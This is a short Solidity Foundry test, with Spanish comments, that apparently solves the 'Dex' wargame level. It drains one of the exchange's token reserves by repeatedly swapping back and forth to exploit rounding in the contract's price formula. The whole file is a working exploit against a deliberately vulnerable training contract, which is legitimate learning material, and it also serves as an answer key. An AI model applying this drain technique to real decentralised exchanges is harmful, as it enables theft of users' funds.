// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Dex.sol";

contract DexTest is Test {
    Dex level;

    function setUp() public {
        level = new Dex(); // el jugador = tx.origin recibe 10 de cada token
    }

    function test_Exploit() public {
        address player = tx.origin;
        address t1 = level.token1();
        address t2 = level.token2();

        vm.startPrank(player, player);
        SwappableToken(t1).approve(address(level), type(uint256).max);
        SwappableToken(t2).approve(address(level), type(uint256).max);

        address from = t1;
        address to = t2;
        for (uint256 i = 0; i < 20; i++) {
            if (level.balanceOf(t1, address(level)) == 0 || level.balanceOf(t2, address(level)) == 0) break;
            uint256 amount = level.balanceOf(from, player);
            uint256 dexFrom = level.balanceOf(from, address(level));
            if (amount > dexFrom) amount = dexFrom; // no pidas más de lo que el Dex puede pagar
            if (amount > 0) level.swap(from, to, amount);
            (from, to) = (to, from);
        }
        vm.stopPrank();

        bool drained = level.balanceOf(t1, address(level)) == 0 || level.balanceOf(t2, address(level)) == 0;
        assertTrue(drained, "no vaciamos ninguna reserva");
    }
}
